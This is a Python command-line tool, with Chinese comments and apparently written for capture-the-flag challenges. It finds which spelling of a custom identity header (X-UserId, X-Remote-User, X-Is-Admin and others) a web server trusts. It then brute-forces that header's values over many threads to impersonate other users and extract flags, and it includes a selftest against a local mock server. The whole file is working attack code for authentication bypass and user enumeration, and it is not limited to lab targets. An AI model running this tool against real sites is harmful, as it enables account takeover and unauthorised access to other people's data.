#!/usr/bin/env python3
"""header_identity —— 自定义身份头发现器(连字符/无连字符/下划线全变体)+ 值域 sweep。

定位:一类"认证来自请求头"的题,卡点往往不是思路,而是**头名拼写**:
同一个人身份头可能叫 X-UserId / X-User-Id / X-USER-ID / X_Uid,
手试 3 个变体没中就会误判"这个站不用头认证"。本工具:

  1) probe  对同一 URL 用**全变体 × 少量值**重放,与无头基线 diff,
            任何状态/长度/正文变化都报出(并抽取身份回显,如 Welcome, X);
  2) sweep  对已生效的头做数值/字典 sweep,按响应聚类去重,
            报出每一个"不同身份"(常见:某个 uid 直接吐 flag)。

注意:头一旦生效,取值语义要先定,再 sweep——
  "invalid UserID (N)" 型 → 头值就是 uid,直接扫数字;
  "Welcome, <name>" 型     → 头值是用户名,用字典扫。

用法:
  header_identity.py probe --url 'http://h/dashboard' --values 1,10032,admin
  header_identity.py probe --url 'http://h/dashboard' --cookie 'session=abc'
  header_identity.py sweep --url 'http://h/dashboard' --header X-UserId --start 1 --end 120000 \\
        --marker 'Welcome, [^<]*' --expect 'flag\\{'

退出码:0=有头生效(或 sweep 命中 --expect);1=全部无差异;2=连通失败。
"""
import argparse
import concurrent.futures
import hashlib
import re
import sys
import urllib.error
import urllib.request

UA = "Mozilla/5.0 (header_identity)"

# 同一身份头的可能拼写(大小写、连字符、下划线、无分隔)
VARIANTS = [
    "X-UserId", "X-User-Id", "X-User-ID", "X-Userid", "X-USER-ID", "X-USERID",
    "X_UserId", "X-User_Id", "X_Uid",
    "X-User", "X-Uid", "X-UID", "X-uid",
    "UserId", "User-Id", "User-ID", "User_Uid",
    "X-Account-Id", "X-AccountId", "X-Customer-Id", "X-Member-Id", "X-Identity",
    "X-Remote-User", "X-Forwarded-User", "X-Auth-User", "X-Authenticated-User",
    "X-Session-User", "X-Username", "X-Email", "X-Admin", "X-Role", "X-Is-Admin",
]


def http(url, headers, timeout=8):
    h = {"User-Agent": UA}
    h.update(headers)
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, headers=h), timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # noqa: BLE001
        return -1, f"__ERR__ {type(e).__name__}".encode()


def sig(status, body):
    return (status, len(body), hashlib.sha1(body[:8192]).hexdigest()[:10])


ERR_WORDS = r"invalid|failed|denied|forbidden|not found|unauthori|error|wrong"


def norm_sig(status, body):
    """归一化签名:把正文里的数字/长随机串抹平,避免"回显了 id"被当成新身份。"""
    t = body.decode("utf-8", "replace")
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"\b[0-9a-f]{8,}\b", "#", t)
    t = re.sub(r"\d+", "#", t)
    t = re.sub(r"\s+", " ", t).strip()
    return (status, t[:400])


def is_errorish(status, body):
    if status >= 400:
        return True
    return bool(re.search(ERR_WORDS, body.decode("utf-8", "replace"), re.I))


def one_line(body, n=90):
    t = body.decode("utf-8", "replace")
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"\s+", " ", t).strip()
    return t[:n]


def base_headers(cfg):
    h = {}
    if cfg.cookie:
        h["Cookie"] = cfg.cookie
    return h


def cmd_probe(cfg):
    bh = base_headers(cfg)
    b_st, b_body = http(cfg.url, bh, cfg.timeout)
    if b_st < 0:
        print(f"[-] 基线请求失败: {one_line(b_body)}", file=sys.stderr)
        return 2
    base = sig(b_st, b_body)
    print(f"== 无头基线: {base}  {one_line(b_body, 70)}")
    values = [v.strip() for v in cfg.values.split(",") if v.strip()]
    hits = []
    for name in VARIANTS:
        for v in values:
            h = dict(bh)
            h[name] = v
            st, b = http(cfg.url, h, cfg.timeout)
            s = sig(st, b)
            if s == base:
                continue
            # 与基线不同:记录(同头多个值只记一次差异类型)
            ident = ""
            if cfg.marker:
                m = re.search(cfg.marker, b.decode("utf-8", "replace"))
                ident = m.group(0).strip() if m else ""
            fl = re.findall(r"flag\{[^}]*\}", b.decode("utf-8", "replace"))
            hits.append((name, v, st, s, ident, fl[0] if fl else ""))
            print(f"[+] {name}: {v:<10} HTTP {st:<4} len={s[1]:<6} {ident[:50]}"
                  + (f"  FLAG={fl[0]}" if fl else ""))
    if not hits:
        print("[-] 全部变体无差异:该 URL 不认身份头(或需要不同路径/方法)。")
        print("    建议:对 /dashboard /profile /admin 分别跑一遍;POST 端点用 --method 支持待扩展。")
        return 1
    names = sorted({h[0] for h in hits})
    print(f"\n[+] 生效头: {names}")
    print(f"    下一步: header_identity.py sweep --url '{cfg.url}' --header '{names[0]}' "
          f"--start 1 --end 120000")
    return 0


def cmd_sweep(cfg):
    bh = base_headers(cfg)
    b_st, b_body = http(cfg.url, bh, cfg.timeout)
    base = sig(b_st, b_body)
    print(f"== 无头基线: {base}")
    seen = {}
    interesting = []
    boring = 0
    done = 0
    rng = list(range(cfg.start, cfg.end + 1))
    if cfg.values:
        rng = [v.strip() for v in cfg.values.split(",") if v.strip()]
    stop = [False]

    def one(v):
        if stop[0]:
            return None
        h = dict(bh)
        h[cfg.header] = str(v)
        st, b = http(cfg.url, h, cfg.timeout)
        return v, st, b

    chunk = 2000
    with concurrent.futures.ThreadPoolExecutor(cfg.threads) as ex:
        for i in range(0, len(rng), chunk):
            if stop[0]:
                break
            for r in ex.map(one, rng[i:i + chunk]):
                if r is None:
                    continue
                v, st, b = r
                done += 1
                nsig = norm_sig(st, b)
                raw_txt = b.decode("utf-8", "replace")
                if nsig in seen:
                    continue
                seen[nsig] = str(v)
                if is_errorish(st, b):
                    boring += 1
                    if boring <= 3:
                        print(f"    (错误形态#{boring}) {cfg.header}: {v} HTTP {st} "
                              f"{one_line(b, 60)}", flush=True)
                    continue
                ident = ""
                if cfg.marker:
                    m = re.search(cfg.marker, raw_txt)
                    ident = m.group(0).strip() if m else ""
                fl = re.findall(r"flag\{[^}]*\}", raw_txt)
                line = f"[+] {cfg.header}: {str(v):<10} HTTP {st:<4} len={len(b):<6} {ident[:60]}"
                if fl:
                    line += f"  FLAG={fl[0]}"
                print(line, flush=True)
                interesting.append(v)
                if cfg.expect and re.search(cfg.expect, raw_txt):
                    print(f"[+] 命中 --expect: {cfg.header}: {v}")
                    stop[0] = True
                    break
                if cfg.limit and len(interesting) >= cfg.limit:
                    print(f"    (已达到 --limit {cfg.limit},停止)")
                    stop[0] = True
                    break
            print(f"    ... 进度 {done}/{len(rng)}(不同类 {len(seen)})", flush=True)
    if not interesting:
        print(f"[-] 扫 {cfg.start}..{cfg.end} 只见到错误形态({boring} 类归一化后),无特权身份。")
        print("    建议:改变头值语义(用户名/邮箱用字典 --values)、换 URL(/, /dashboard, /profile)。")
        return 1
    print(f"[+] 特权身份 {len(interesting)} 个: {interesting[:10]}")
    return 0


# ---------------- selftest ----------------
def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    FLAG = "flag{selftest-header-uid}"

    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            uid = self.headers.get("X-UserId")  # 只认这一种拼写
            if uid is None:
                body, code = b"Authentication Failed: missing UserID", 401
            else:
                try:
                    n = int(uid)
                except ValueError:
                    n = -1
                if n == 42:
                    body, code = f"Welcome, Flag {FLAG}".encode(), 200
                elif n == 10032:
                    body, code = b"Welcome, John Doe", 200
                else:
                    body, code = f"Authentication Failed: invalid UserID ({n})".encode(), 401
            self.send_response(code)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{port}/dashboard"

    ns = argparse.Namespace(url=url, cookie="", values="1,10032", marker=r"Welcome, [^<]*",
                            timeout=5)
    print("== probe")
    rc1 = cmd_probe(ns)
    ok_probe = rc1 == 0
    ns2 = argparse.Namespace(url=url, cookie="", header="X-UserId", start=1, end=60,
                             values=None, marker=r"Welcome, [^<]*", expect=None,
                             limit=20, timeout=5, threads=8)
    print("== sweep")
    rc2 = cmd_sweep(ns2)
    ok_sweep = rc2 == 0
    srv.shutdown()
    fails = sum(x is False for x in (ok_probe, ok_sweep))
    print(f"\n[{'PASS' if ok_probe else 'FAIL'}] probe 发现生效头(需命中 X-UserId 拼写)")
    print(f"[{'PASS' if ok_sweep else 'FAIL'}] sweep 找到特权 uid = 42")
    print(f"selftest {'OK' if fails == 0 else 'FAILED'} ({2 - fails}/2)")
    return 0 if fails == 0 else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="自定义身份头发现 + 值域 sweep")
    sub = ap.add_subparsers(dest="cmd")
    p1 = sub.add_parser("probe")
    p1.add_argument("--url", required=True)
    p1.add_argument("--cookie", default="")
    p1.add_argument("--values", default="1,10032,admin")
    p1.add_argument("--marker", default=r"Welcome, [^<]*")
    p1.add_argument("--timeout", type=float, default=8)
    p2 = sub.add_parser("sweep")
    p2.add_argument("--url", required=True)
    p2.add_argument("--header", required=True)
    p2.add_argument("--cookie", default="")
    p2.add_argument("--start", type=int, default=1)
    p2.add_argument("--end", type=int, default=1000)
    p2.add_argument("--values", default=None, help="改用字典扫(逗号分隔)")
    p2.add_argument("--marker", default=r"Welcome, [^<]*")
    p2.add_argument("--expect", default=None, help="命中该正则即停(如 flag\\{ 或 admin)")
    p2.add_argument("--limit", type=int, default=25, help="最多报多少类不同身份")
    p2.add_argument("--threads", type=int, default=24)
    p2.add_argument("--timeout", type=float, default=8)
    a = ap.parse_args()
    if not a.cmd:
        ap.print_help()
        return 2
    return cmd_probe(a) if a.cmd == "probe" else cmd_sweep(a)


if __name__ == "__main__":
    sys.exit(main())
